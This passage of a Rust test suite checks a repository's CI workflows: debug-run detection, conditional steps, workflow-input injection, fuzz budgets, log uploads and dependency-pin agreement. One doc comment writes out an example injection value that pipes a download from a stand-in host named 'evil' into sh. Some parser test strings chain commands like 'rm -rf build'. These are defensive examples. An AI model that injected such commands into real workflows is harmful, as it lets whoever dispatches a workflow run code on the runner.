        let skippable = chores.replace(
            "  test:unit:\n",
            "  test:unit:\n    sources: ['src/**/*.rs']\n",
        );
        assert_ne!(skippable, chores, "the mutation must actually apply");
        assert!(
            gating(&workflow, &skippable).is_empty(),
            "a test:unit chore may skip as up to date gates nothing"
        );
    }
}

/// The parser is the part of this that can rot, checked against each
/// shape it has to tell apart.
mod parser {
    use super::checking_debug_runs;

    /// The trap this repository's own `ci.yml` contains: the debug
    /// command quoted verbatim in the comment explaining the step.
    /// `-r` IS `--release`, IN EVERY SPELLING CLAP ACCEPTS (#158). Each of
    /// these compiles with overflow checks off and counted as the debug
    /// run; the controls beside them are not release and still count.
    #[test]
    fn the_short_release_flag_does_not_count_in_any_spelling() {
        for line in [
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -r --all-targets",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -qr --all-targets",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -rq --all-targets",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -j4 -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -j 4 -r --lib",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --features x -r",
            "EXPECT_OVERFLOW_CHECKS=1 /usr/bin/cargo test --locked -r --lib",
            "EXPECT_OVERFLOW_CHECKS=1 cargo +1.95.0 test --locked -r --lib",
            "true&&EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -r --lib",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib 2>&1 -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --features 'a;b' -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --features \"a&&b\" -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --features a\\;b -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked '-r'",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked \"-qr\"",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked \\-r",
        ] {
            assert_eq!(
                checking_debug_runs(line),
                Vec::<String>::new(),
                "{line} builds the release profile"
            );
        }
        for line in [
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --all-targets -- -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --features r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -F r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -pr --lib",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -j r --lib",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib && rm -rf build",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib; echo -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib&&rm -rf build",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib;echo -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib|tee -r",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked -- '-r'",
            "EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib && echo 'cargo test -r'",
        ] {
            assert_eq!(
                checking_debug_runs(line).len(),
                1,
                "{line}: the r is a value or the harness's, and the run is debug"
            );
        }
    }

    #[test]
    fn a_debug_run_quoted_in_a_comment_does_not_count() {
        let yaml = "\
jobs:
  test:
    steps:
      # Measured on this branch:
      #     EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib   ->  EXIT=101
      - run: cargo test --locked --release
";
        assert_eq!(
            checking_debug_runs(yaml),
            Vec::<String>::new(),
            "a debug command quoted inside a comment is documentation, not a run"
        );
    }

    #[test]
    fn a_real_checking_debug_run_counts() {
        let yaml = "\
jobs:
  test:
    steps:
      - run: cargo test --locked --release
      - run: EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib
";
        assert_eq!(
            checking_debug_runs(yaml),
            vec!["- run: EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib".to_string()],
        );
    }

    /// A debug step present but never asked to check anything buys
    /// nothing over deleting it -- the whole point of the handshake.
    #[test]
    fn a_debug_run_without_the_handshake_does_not_count() {
        let yaml = "      - run: cargo test --locked --lib\n";
        assert_eq!(
            checking_debug_runs(yaml),
            Vec::<String>::new(),
            "the step runs but nothing checks the build it produced"
        );
    }

    /// A handshake on a release run proves nothing: the checks are
    /// legitimately off there.
    #[test]
    fn the_handshake_on_a_release_run_does_not_count() {
        let yaml = "      - run: EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --release\n";
        assert_eq!(checking_debug_runs(yaml), Vec::<String>::new());
    }

    /// An inline trailing comment naming `--release` must not disqualify
    /// a genuine debug run.
    #[test]
    fn a_trailing_comment_naming_release_does_not_disqualify_a_debug_run() {
        let yaml =
            "      - run: EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib  # deliberately not --release\n";
        assert_eq!(
            checking_debug_runs(yaml),
            vec!["- run: EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --lib".to_string()],
        );
    }

    /// A STEP THAT RUNS NO COMMAND MAY BE CONDITIONAL (#264).
    ///
    /// `actions/upload-artifact` has no `run:`. It cannot pass, cannot
    /// mask a failure and cannot make a red job green — and without
    /// `if: always()` GitHub skips it whenever an earlier step failed,
    /// which is the only time keeping the log is worth anything. The
    /// blanket ban made the quiet suite's logs unkeepable on exactly
    /// the runs that need them.
    fn check_job(steps: &str) {
        let text = format!(
            "on:\n  pull_request:\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n{steps}"
        );
        let document = super::load_document(&text, std::path::Path::new("synthetic.yml"));
        let job = super::job(&document, "test", std::path::Path::new("synthetic.yml"));
        super::assert_unconditional(job, "test", "ci.yml");
    }

    #[test]
    fn a_step_that_runs_nothing_may_carry_a_condition() {
        check_job(
            "      - uses: actions/upload-artifact@v4\n        if: always()\n        with:\n          name: logs\n",
        );
    }

    #[test]
    #[should_panic(expected = "must not be conditional")]
    fn a_step_that_runs_a_command_may_not() {
        check_job("      - run: cargo test --locked --release\n        if: always()\n");
    }

    /// And `continue-on-error:` stays refused whatever the step is: on
    /// an upload it says a failed upload does not matter, which is a
    /// different claim from "run this even after a failure".
    #[test]
    #[should_panic(expected = "continue-on-error")]
    fn a_step_that_runs_nothing_may_still_not_be_allowed_to_fail() {
        check_job("      - uses: actions/upload-artifact@v4\n        continue-on-error: true\n");
    }

    /// A profile named another way still disqualifies the run.
    #[test]
    fn a_profile_flag_disqualifies_a_run_even_with_the_handshake() {
        let yaml =
            "      - run: EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --profile release-with-debug --lib\n";
        assert_eq!(checking_debug_runs(yaml), Vec::<String>::new());
    }
}

// ---------------------------------------------------------------- dispatch inputs

/// Every `${{ ... }}` expression in `run` that reads a workflow input.
///
/// GitHub substitutes an expression into a `run:` script BEFORE the shell
/// sees it, so an input quoted there is not a shell string: `"${{
/// inputs.seconds }}"` given `1"; curl evil | sh; "` is three commands.
/// An input reaches a step safely only through `env:`, where the shell
/// receives it as a variable's value and never parses it (#304).
fn inputs_interpolated(run: &str) -> Vec<String> {
    let mut found = Vec::new();
    let mut rest = run;
    while let Some(open) = rest.find("${{") {
        let after = &rest[open + 3..];
        let Some(close) = after.find("}}") else {
            break;
        };
        let expression = after[..close].trim();
        if expression
            .split(|c: char| !(c.is_alphanumeric() || c == '.' || c == '_'))
            .any(|word| word.starts_with("inputs.") || word.starts_with("github.event.inputs."))
        {
            found.push(format!("${{{{ {expression} }}}}"));
        }
        rest = &after[close + 2..];
    }
    found
}

/// Every step of every job in `workflow` whose `run:` interpolates an input.
///
/// A job that calls a reusable workflow (a job-level `uses:`) has no
/// steps here and runs no shell of its own: its `with:` values are
/// passed as inputs, not pasted into a script, so it is not scanned.
fn steps_interpolating_inputs(workflow: &str, path: &Path) -> Vec<String> {
    let document = load_document(workflow, path);
    let Some(jobs) = field(&document, "jobs").and_then(Yaml::as_mapping) else {
        panic!("{} has no jobs", path.display());
    };
    let mut offending = Vec::new();
    for (name, job) in jobs {
        let name = name.as_str().unwrap_or("?");
        if field(job, "uses").is_some() {
            continue;
        }
        for step in steps_of(job, name) {
            for expression in inputs_interpolated(run_of(step)) {
                offending.push(format!("jobs.{name}: {expression}"));
            }
        }
    }
    offending
}

/// No workflow pastes a dispatch input into a shell script (#304).
///
/// Every workflow, not only fuzz.yml: the next `workflow_dispatch` input
/// added anywhere is the same injection.
#[test]
fn no_run_step_interpolates_a_workflow_input() {
    let dir = manifest_dir().join(".github").join("workflows");
    let entries =
        std::fs::read_dir(&dir).unwrap_or_else(|e| panic!("cannot list {}: {e}", dir.display()));
    let mut read = 0;
    let mut offending = Vec::new();
    for entry in entries {
        let path = entry.expect("a directory entry").path();
        if path.extension().and_then(|e| e.to_str()) != Some("yml") {
            continue;
        }
        read += 1;
        for hit in steps_interpolating_inputs(&read_or_panic(&path), &path) {
            offending.push(format!("{}: {hit}", path.display()));
        }
    }
    assert!(read > 0, "no workflows found under {}", dir.display());
    assert!(
        offending.is_empty(),
        "these run: steps paste a workflow input into the shell, so whoever can \
         dispatch the workflow can run commands on the runner. Pass the input \
         through the step's env: and read it as a variable instead:\n{}",
        offending.join("\n")
    );
}

/// The job's time limit in seconds, and the fuzzing budget
/// `scripts/fuzz-all.sh` enforces.
fn fuzz_budgets() -> (u64, u64) {
    let path = workflow_path("fuzz.yml");
    let workflow = read_or_panic(&path);
    let document = load_document(&workflow, &path);
    let timeout = field(job(&document, "fuzz", &path), "timeout-minutes")
        .and_then(Yaml::as_integer)
        .unwrap_or_else(|| panic!("{} jobs.fuzz has no timeout-minutes", path.display()));
    let script = read_or_panic(&manifest_dir().join("scripts").join("fuzz-all.sh"));
    let budget = script
        .lines()
        .find_map(|l| l.trim().strip_prefix("total_budget="))
        .and_then(|v| v.trim().parse::<u64>().ok())
        .expect("scripts/fuzz-all.sh sets total_budget=<seconds>");
    (
        u64::try_from(timeout).expect("a positive timeout") * 60,
        budget,
    )
}

/// The fuzzing budget leaves room inside the job's timeout for the build
/// and the reproducer upload, so a dispatch can never run the job into
/// its timeout with a finding still on the runner (#304).
#[test]
fn the_fuzz_budget_fits_inside_the_fuzz_jobs_timeout() {
    let (timeout, budget) = fuzz_budgets();
    // Building cargo-fuzz uncached, and each target under the sanitizer,
    // is most of half an hour on a GitHub runner.
    let headroom = 30 * 60;
    assert!(
        budget + headroom <= timeout,
        "scripts/fuzz-all.sh allows {budget}s of fuzzing, which with {headroom}s for \
         the builds does not fit fuzz.yml's {timeout}s timeout"
    );
}

/// The reproducers are kept when the run is cancelled or times out, not
/// only when a step fails: a run stopped at its timeout still holds every
/// crash the earlier targets found (#304).
#[test]
fn the_fuzz_reproducers_are_kept_on_a_cancelled_run() {
    let path = workflow_path("fuzz.yml");
    let workflow = read_or_panic(&path);
    let document = load_document(&workflow, &path);
    let fuzz = job(&document, "fuzz", &path);
    let upload = steps_of(fuzz, "fuzz")
        .iter()
        .find(|s| is_artifact_step(s, "upload-artifact", "fuzz-artifacts"))
        .unwrap_or_else(|| panic!("{} uploads no fuzz-artifacts", path.display()));
    let condition = field(upload, "if").and_then(Yaml::as_str).unwrap_or("");
    let words: String = condition.split_whitespace().collect();
    assert!(
        words.contains("failure()") && words.contains("cancelled()"),
        "{}: the fuzz-artifacts upload runs on `{condition}`; it must run on \
         `failure() || cancelled()`, or a timed-out run throws its reproducers away",
        path.display()
    );
}

mod dispatch_inputs {
    use super::{inputs_interpolated, steps_interpolating_inputs};
    use std::path::Path;

    /// A job that calls a reusable workflow has no `steps:`; the scan
    /// passes over it and still reports the job after it (#485).
    #[test]
    fn a_reusable_workflow_call_is_passed_over_and_the_next_job_still_checked() {
        let workflow = "\
on: workflow_dispatch
jobs:
  cli:
    uses: owner/repo/.github/workflows/release-cli.yml@0123456789abcdef0123456789abcdef01234567
    with:
      version: ${{ inputs.x }}
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo ${{ inputs.x }}
";
        assert_eq!(
            steps_interpolating_inputs(workflow, Path::new("call.yml")),
            vec!["jobs.build: ${{ inputs.x }}"]
        );
    }

    /// A job with neither `steps:` nor a job-level `uses:` is malformed,
    /// and the scan still refuses it rather than passing over it (#485).
    #[test]
    #[should_panic(expected = "jobs.broken has no steps")]
    fn a_job_with_no_steps_and_no_uses_still_fails() {
        let workflow = "\
on: workflow_dispatch
jobs:
  broken:
    runs-on: ubuntu-latest
";
        steps_interpolating_inputs(workflow, Path::new("broken.yml"));
    }

    #[test]
    fn an_input_in_a_run_script_is_found() {
        assert_eq!(
            inputs_interpolated("./scripts/fuzz-all.sh \"${{ inputs.seconds || '120' }}\""),
            vec!["${{ inputs.seconds || '120' }}"]
        );
        assert_eq!(
            inputs_interpolated("echo ${{github.event.inputs.x}}"),
            vec!["${{ github.event.inputs.x }}"]
        );
    }

    #[test]
    fn other_expressions_and_env_reads_are_not() {
        assert!(inputs_interpolated("./scripts/fuzz-all.sh \"$SECONDS_PER_TARGET\"").is_empty());
        assert!(inputs_interpolated("echo ${{ matrix.os }} ${{ runner.arch }}").is_empty());
        assert!(inputs_interpolated("echo ${{ steps.myinputs.outputs.x }}").is_empty());
    }
}

/// The #306 rule, proved on small workflows rather than the real one.
mod tier_log_uploads {
    use super::unguarded_log_uploads as unguarded;
    use super::{
        direct_upload_steps, unkept_tier_logs, CORE_UPLOAD_ARTIFACT, DIRECT_UPLOAD_ARTIFACT,
    };

    const CHORES: &str = "\
tasks:
  lint:
    cmds: ['cargo fmt --check']
  test:unit:
    cmds: ['../rust-fs-core/scripts/tier.sh test:unit unit 1 1 -- cargo test']
  test:
    cmds:
      - task: test:unit
";

    fn job(steps: &str) -> String {
        format!(
            "on:\n  pull_request:\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n{steps}"
        )
    }

    fn upload(condition: &str, missing: &str) -> String {
        format!(
            "      - uses: {CORE_UPLOAD_ARTIFACT}latest\n        if: {condition}\n        with:\n          \
             name: logs\n          path: tmp/logs/*.log\n          if-no-files-found: {missing}\n"
        )
    }

    const TIER: &str =
        "      - run: chore lint\n        id: lint\n      - run: chore test\n        id: tier\n";

    #[test]
    fn always_alone_is_reported() {
        let found = unguarded(
            &job(&format!("{TIER}{}", upload("always()", "error"))),
            CHORES,
        );
        assert_eq!(found.len(), 1, "{found:?}");
    }

    #[test]
    fn waiting_for_the_tier_passes() {
        for condition in [
            "always() && steps.tier.outcome != 'skipped'",
            "${{ always() && steps.tier.conclusion != 'skipped' }}",
        ] {
            let found = unguarded(
                &job(&format!("{TIER}{}", upload(condition, "error"))),
                CHORES,
            );
            assert_eq!(found, Vec::<String>::new(), "{condition}");
        }
    }

    /// Lint writes no log, so it having run proves nothing is there.
    #[test]
    fn waiting_for_a_step_that_writes_no_log_is_reported() {
        let condition = "always() && steps.lint.outcome != 'skipped'";
        let found = unguarded(
            &job(&format!("{TIER}{}", upload(condition, "error"))),
            CHORES,
        );
        assert_eq!(found.len(), 1, "{found:?}");
    }

    /// A step after the upload cannot have filled the path it reads.
    #[test]
    fn waiting_for_a_later_step_is_reported() {
        let condition = "always() && steps.tier.outcome != 'skipped'";
        let found = unguarded(
            &job(&format!("{}{TIER}", upload(condition, "error"))),
            CHORES,
        );
        assert_eq!(found.len(), 1, "{found:?}");
    }

    /// `chore test` reaches its tiers by re-entering chore, as the real
    /// chores.yml does, not through a `task:` item.
    #[test]
    fn a_tier_reached_by_re_entering_chore_counts() {
        let chores = "\
tasks:
  lint:
    cmds: ['cargo fmt --check']
  test:unit:
    cmds: ['../rust-fs-core/scripts/tier.sh test:unit unit 1 1 -- cargo test']
  test:
    cmds:
      - |
        set -eu
        \"{{.CHORE_EXE}}\" test:unit
";
        let condition = "always() && steps.tier.outcome != 'skipped'";
        let found = unguarded(
            &job(&format!("{TIER}{}", upload(condition, "error"))),
            chores,
        );
        assert_eq!(found, Vec::<String>::new());
    }

    #[test]
    fn an_upload_that_tolerates_an_empty_path_or_has_no_condition_is_not_reported() {
        let warn = unguarded(
            &job(&format!("{TIER}{}", upload("always()", "warn"))),
            CHORES,
        );
        assert_eq!(warn, Vec::<String>::new());
        let plain = format!(
            "{TIER}      - uses: {CORE_UPLOAD_ARTIFACT}latest\n        with:\n          name: logs\n          \
             path: tmp/logs/*.log\n          if-no-files-found: error\n"
        );
        assert_eq!(unguarded(&job(&plain), CHORES), Vec::<String>::new());
    }

    /// A direct upload is refused; the waiting action is the only accepted one.
    #[test]
    fn a_direct_upload_is_refused_and_the_waiting_action_is_accepted() {
        let direct = format!(
            "on:\n  pull_request:\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: {DIRECT_UPLOAD_ARTIFACT}v7\n"
        );
        assert_eq!(direct_upload_steps(&direct), vec!["jobs.t step 0"]);
        let core = format!(
            "on:\n  pull_request:\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: {CORE_UPLOAD_ARTIFACT}latest\n"
        );
        assert_eq!(direct_upload_steps(&core), Vec::<String>::new());
    }

    /// A job that runs a tier and keeps no logs is still refused; keeping
    /// them through the waiting action at the logs path is accepted.
    #[test]
    fn a_job_that_keeps_no_logs_is_refused() {
        assert_eq!(unkept_tier_logs(&job(TIER), CHORES), vec!["jobs.t"]);
        let direct = format!(
            "{TIER}      - uses: {DIRECT_UPLOAD_ARTIFACT}v7\n        if: always()\n        with:\n          \
             path: tmp/logs/*.log\n"
        );
        assert_eq!(unkept_tier_logs(&job(&direct), CHORES), vec!["jobs.t"]);
        let wrong_path = format!(
            "{TIER}      - uses: {CORE_UPLOAD_ARTIFACT}latest\n        if: always()\n        with:\n          \
             path: fixtures.tar.gz\n"
        );
        assert_eq!(unkept_tier_logs(&job(&wrong_path), CHORES), vec!["jobs.t"]);
        let kept = format!("{TIER}{}", upload("always()", "error"));
        assert_eq!(unkept_tier_logs(&job(&kept), CHORES), Vec::<String>::new());
    }
}

/// Which `rust-fs-core` this crate is built against, as stated in one file.
///
/// Four spellings, because the pin is a dependency version in a
/// manifest, a resolved version in a lockfile, a `FS_CORE_REF` variable
/// in `chores.yml` or a workflow, and potentially an argument to
/// `git clone --branch`. All are returned normalised without the
/// leading `v`, paired with the spelling that produced them so a
/// failure names what to edit.
///
/// A comment is not a declaration. `chores.yml` explains its pin in
/// prose that names two versions, and a scan that read those would
/// report a disagreement nobody can fix.
///
/// A value that is not a literal version is not a declaration either:
/// `release.yml` clones `--branch "$(pin FS_CORE_REF)"`, which reads the
/// `chores.yml` variable and is not a second, independent pin.
fn am_fs_core_versions_declared(text: &str) -> Vec<(String, String)> {
    let mut found = Vec::new();
    let mut in_core_lock_entry = false;
    for line in text.lines() {
        let line = line.trim();
        if line.starts_with('#') {
            continue;
        }
        if line.starts_with("[[") || line.is_empty() {
            in_core_lock_entry = false;
        }
        if line == "name = \"rust-fs-core\"" {
            in_core_lock_entry = true;
            continue;
        }
        if in_core_lock_entry && line.starts_with("version") {
            if let Some(v) = quoted_value_after(line, "version") {
                found.push((
                    "the lockfile's resolved rust-fs-core `version`".to_string(),
                    v,
                ));
            }
            in_core_lock_entry = false;
            continue;
        }
        if line.starts_with("rust-fs-core") {
            if let Some(v) = quoted_value_after(line, "version") {
                // `=0.4.3` is an exact requirement on the same release
                // the other spellings name as `0.4.3`.
                let v = v.strip_prefix('=').unwrap_or(&v).trim().to_string();
                found.push(("the rust-fs-core dependency's `version`".to_string(), v));
            }
        }
        if let Some(rest) = line.split_once("FS_CORE_SCRIPTS_REF:") {
            if let Some(v) = as_version(rest.1) {
                found.push(("`FS_CORE_SCRIPTS_REF`".to_string(), v));
            } else if as_latest(rest.1) {
                found.push(("`FS_CORE_SCRIPTS_REF`".to_string(), "latest".to_string()));
            }
        }
        if let Some(rest) = line.split_once("FS_CORE_REF:") {
            if let Some(v) = as_version(rest.1) {
                found.push(("`FS_CORE_REF`".to_string(), v));
            } else if as_latest(rest.1) {
                found.push(("`FS_CORE_REF`".to_string(), "latest".to_string()));
            }
        }
        if let Some(rest) = line.split_once("core-ref:") {
            if let Some(v) = as_version(rest.1) {
                found.push(("the release-cli call's `core-ref`".to_string(), v));
            } else if as_latest(rest.1) {
                found.push((
                    "the release-cli call's `core-ref`".to_string(),
                    "latest".to_string(),
                ));
            }
        }
        if line.contains("rust-fs-core") {
            if let Some(rest) = line.split_once("--branch ") {
                if let Some(v) = as_version(rest.1.split_whitespace().next().unwrap_or("")) {
                    found.push(("the `git clone --branch` ref".to_string(), v));
                }
            }
        }
    }
    found
}

/// The value of `key = "..."` on a line, if it is there.
fn quoted_value_after(line: &str, key: &str) -> Option<String> {
    let after = line.split_once(key)?.1;
    let after = after.trim_start().strip_prefix('=')?.trim_start();
    let inner = after.strip_prefix('"')?;
    let end = inner.find('"')?;
    Some(inner[..end].to_string())
}

/// `latest` is the ref every sibling checkout is on (owner policy): the tag
/// core's own release moves, so it follows the newest release by itself.
fn as_latest(raw: &str) -> bool {
    let t = raw.trim().trim_matches(|c| c == '"' || c == '\'');
    let t = t
        .split(|c: char| c.is_whitespace() || c == '#')
        .next()
        .unwrap_or("");
    t == "latest"
}

/// `v0.2.13`, `"0.2.13"` and `0.2.13` are the same pin; `"$FS_CORE_REF"`
/// and `latest` are not pins at all.
fn as_version(raw: &str) -> Option<String> {
    let t = raw.trim().trim_matches(|c| c == '"' || c == '\'');
    let t = t.strip_prefix('v').unwrap_or(t);
    let parts: Vec<&str> = t.split('.').collect();
    if parts.len() == 3
        && parts
            .iter()
            .all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))
    {
        Some(t.to_string())
    } else {
        None
    }
}

/// Every file known to declare the pin, each exactly once.
///
/// A fixed list rather than a walk: the point is that each of these is
/// known to carry a pin, so one that stops carrying it is a failure
/// rather than a file the walk no longer visits. The workflows are
/// walked as well (see the guard), because none of them carries a pin
/// today -- `fuzz.yml` and `ci.yml` get the sibling through `chore
/// siblings`, `release.yml` reads `FS_CORE_REF` out of `chores.yml` --
/// and one that starts to must agree too.
const AM_FS_CORE_DECLARATIONS: usize = 6;

const FILES_THAT_PIN_AM_FS_CORE: &[(&str, usize)] = &[
    ("Cargo.toml", 1),
    ("Cargo.lock", 1),
    ("fuzz/Cargo.toml", 1),
    ("fuzz/Cargo.lock", 1),
    // Twice: the crate ref and the sibling scripts ref, both `latest`.
    ("chores.yml", 2),
];

/// Every file that names the `rust-fs-core` this crate is built against
/// names the same one.
///
/// `fuzz/Cargo.toml` said `0.2.10` (and `fuzz/Cargo.lock` resolved
/// 0.2.10) while `Cargo.toml`, `Cargo.lock` and `chores.yml` said
/// 0.2.13, and nothing compared them. It did not break the build,
/// because `version = "0.2.10"` is `^0.2.10` and 0.2.13 satisfies it,
/// so it would have stayed wrong silently until core reached 0.3 and
/// the fuzz build broke detached from the change that caused it (#366).
/// A sibling crate with the same drift in its fuzz workflow ran its
/// nightly fuzz red four nights running on an overflow core had
/// already fixed and shipped.
///
/// The count is asserted as well as the agreement. A scan that stopped
/// matching would otherwise report perfect agreement among nothing.
#[test]
fn every_declaration_of_the_am_fs_core_pin_names_the_same_version() {
    let root = manifest_dir();
    let mut declared: Vec<(String, String, String)> = Vec::new();
    let mut miscounted = Vec::new();

    for (rel, expected) in FILES_THAT_PIN_AM_FS_CORE {
        let found = am_fs_core_versions_declared(&read_or_panic(&root.join(rel)));
        if found.len() != *expected {
            miscounted.push(format!("{rel}: expected {expected}, found {}", found.len()));
        }
        for (spelling, version) in found {
            declared.push((rel.to_string(), spelling, version));
        }
    }

    assert!(
        miscounted.is_empty(),
        "each of FILES_THAT_PIN_AM_FS_CORE must declare the rust-fs-core pin as many \
         times as it is listed to, and these do not: {miscounted:?}. Either the pin moved somewhere this \
         guard does not read -- in which case update FILES_THAT_PIN_AM_FS_CORE -- or \
         the file stopped pinning the sibling and now builds against whatever is \
         checked out."
    );
    assert_eq!(
        declared.len(),
        AM_FS_CORE_DECLARATIONS,
        "the scan found {} rust-fs-core declarations across the listed files, not {}",
        declared.len(),
        AM_FS_CORE_DECLARATIONS,
    );

    let workflows = root.join(".github/workflows");
    let mut entries: Vec<PathBuf> = std::fs::read_dir(&workflows)
        .unwrap_or_else(|e| panic!("cannot list {}: {e}", workflows.display()))
        .map(|e| e.expect("workflow dir entry").path())
        .filter(|p| p.extension().is_some_and(|x| x == "yml" || x == "yaml"))
        .collect();
    entries.sort();
    assert!(
        !entries.is_empty(),
        "found no workflows under {}: the walk that checks them for an rust-fs-core pin \
         would check nothing",
        workflows.display()
    );
    for path in entries {
        let rel = path
            .strip_prefix(&root)
            .unwrap_or(&path)
            .display()
            .to_string();
        for (spelling, version) in am_fs_core_versions_declared(&read_or_panic(&path)) {
            declared.push((rel.clone(), spelling, version));
        }
    }

    // A manifest names a range (`0`, never `=0.5.1`: the lock is the one
    // place a version is written), so the release every other declaration
    // is compared with is the first one that names a whole release.
    let first = declared
        .iter()
        .find(|(_, _, v)| v.split('.').count() == 3)
        .expect("a lock file or FS_CORE_REF names a whole rust-fs-core release");
    let agreed = &first.2;
    let refs: Vec<_> = declared.iter().filter(|(_, _, v)| *v == "latest").collect();
    assert!(
        !refs.is_empty(),
        "no declaration is a sibling ref, so nothing here says `latest`"
    );
    let disagreeing: Vec<String> = declared
        .iter()
        .filter(|(_, _, v)| *v != "latest" && !same_release(v, agreed))
        .map(|(file, spelling, v)| format!("{file}: {spelling} says {v}"))
        .collect();
    assert!(
        disagreeing.is_empty(),
        "the rust-fs-core pin disagrees across the files that declare it. \
         {}: {} says {agreed}, but {disagreeing:?}. A bump has to move every \
         one of them; the one left behind keeps building against a release \
         the rest of the crate has moved past, and nothing else says so.",
        first.0,
        first.1,
    );
    let stale: Vec<String> = refs
        .iter()
        .filter(|(_, _, v)| *v != "latest")
        .map(|(file, spelling, v)| format!("{file}: {spelling} says {v}"))
        .collect();
    assert!(
        stale.is_empty(),
        "every sibling ref must be `latest`, the tag core's release moves; \
         {stale:?} is a fixed ref that goes stale"
    );
}

/// Whether two declarations name the same release: equal, or one is a
/// manifest's `major` or `major.minor` requirement (`0` or `0.5`, which
/// cargo reads as `^0` and `^0.5`) and the other a release it admits
/// (`0.5.0`), as the lock and `FS_CORE_REF` name it.
fn same_release(a: &str, b: &str) -> bool {
    let line = |short: &str, long: &str| {
        short.split('.').count() < 3
            && long
                .strip_prefix(short)
                .is_some_and(|rest| rest.starts_with('.'))
    };
    a == b || line(a, b) || line(b, a)
}

#[test]
fn a_minor_requirement_names_the_releases_of_its_line() {
    assert!(same_release("0.5", "0.5.0"));
    assert!(same_release("0", "0.5.2"));
    assert!(!same_release("0", "1.0.0"));
    assert!(same_release("0.5.3", "0.5"));
    assert!(same_release("0.5.0", "0.5.0"));
    assert!(!same_release("0.5", "0.50.0"));
    assert!(!same_release("0.5", "0.4.3"));
    assert!(!same_release("0.5.0", "0.5.1"));
}

/// The oldest `rust-fs-core` release that carries the shared tree
/// source: `TreeSource`, recursive export reporting every item, name
/// collision refusals, `--preserve=links`, `--preserve=times`, progress
/// on stderr and cancellation before publication.
const CORE_WITH_TREE_SOURCE: [u64; 3] = [0, 3, 15];

/// The `rust-fs-core` this crate is pinned to carries the shared tree
/// source that `export --recursive` (#546) adapts.
///
/// 0.3.14 carries only `FileSource` and single-file export, so
/// recursive export cannot be wired against it without copying the
/// shared engine into this driver (#570).
///
/// Cargo.toml names a range, so the release built is the one Cargo.lock
/// resolved (every build is `--locked`).
#[test]
fn the_rust_fs_core_pin_carries_the_shared_tree_source() {
    let root = manifest_dir();
    let (_, pinned) = am_fs_core_versions_declared(&read_or_panic(&root.join("Cargo.lock")))
        .into_iter()
        .next()
        .expect("Cargo.lock resolves rust-fs-core");
    let parts: Vec<u64> = pinned
        .split('.')
        .map(|p| p.parse().expect("the rust-fs-core pin is numeric"))
        .collect();
    assert!(
        parts.as_slice() >= CORE_WITH_TREE_SOURCE.as_slice(),
        "rust-fs-core is pinned at {pinned}, older than {CORE_WITH_TREE_SOURCE:?}, the \
         first release carrying the shared tree source recursive export needs"
    );
}

mod core_pin_parser {
    use super::{am_fs_core_versions_declared, as_version};

    fn dep(v: &str) -> Vec<(String, String)> {
        vec![(
            "the rust-fs-core dependency's `version`".to_string(),
            v.to_string(),
        )]
    }

    /// The real dependency line, in both manifests' shape.
    #[test]
    fn a_path_dependency_declares_its_version() {
        let toml = "rust-fs-core = { path = \"../rust-fs-core\", version = \"0.2.13\" }\n";
        assert_eq!(am_fs_core_versions_declared(toml), dep("0.2.13"));
    }

    /// The manifests name core by an exact version and no path: the
    /// `=` is the requirement's operator, not part of the release.
    #[test]
    fn an_exact_requirement_declares_its_version() {
        let toml = "rust-fs-core = { version = \"=0.4.3\" }\n";
        assert_eq!(am_fs_core_versions_declared(toml), dep("0.4.3"));
    }

    /// A lockfile's package entry declares the version it resolved; a
    /// dependency list naming the package does not.
    #[test]
    fn a_lockfile_entry_declares_its_version_and_a_dependency_list_does_not() {
        let lock = "[[package]]\nname = \"rust-fs-core\"\nversion = \"0.2.10\"\n\n\
                    [[package]]\nname = \"rust-fs-ext4\"\nversion = \"0.6.0\"\n\
                    dependencies = [\n \"rust-fs-core\",\n]\n";
        assert_eq!(
            am_fs_core_versions_declared(lock),
            vec![(
                "the lockfile's resolved rust-fs-core `version`".to_string(),
                "0.2.10".to_string()
            )],
        );
    }

    /// The `chores.yml` spelling, with and without the `v`.
    #[test]
    fn the_env_variable_declares_its_version() {
        assert_eq!(
            am_fs_core_versions_declared("  FS_CORE_REF: v0.2.13\n"),
            vec![("`FS_CORE_REF`".to_string(), "0.2.13".to_string())],
        );
    }

    /// The clone spelling, which is how a workflow would carry a pin of
    /// its own.
    #[test]
    fn a_clone_branch_declares_its_version() {
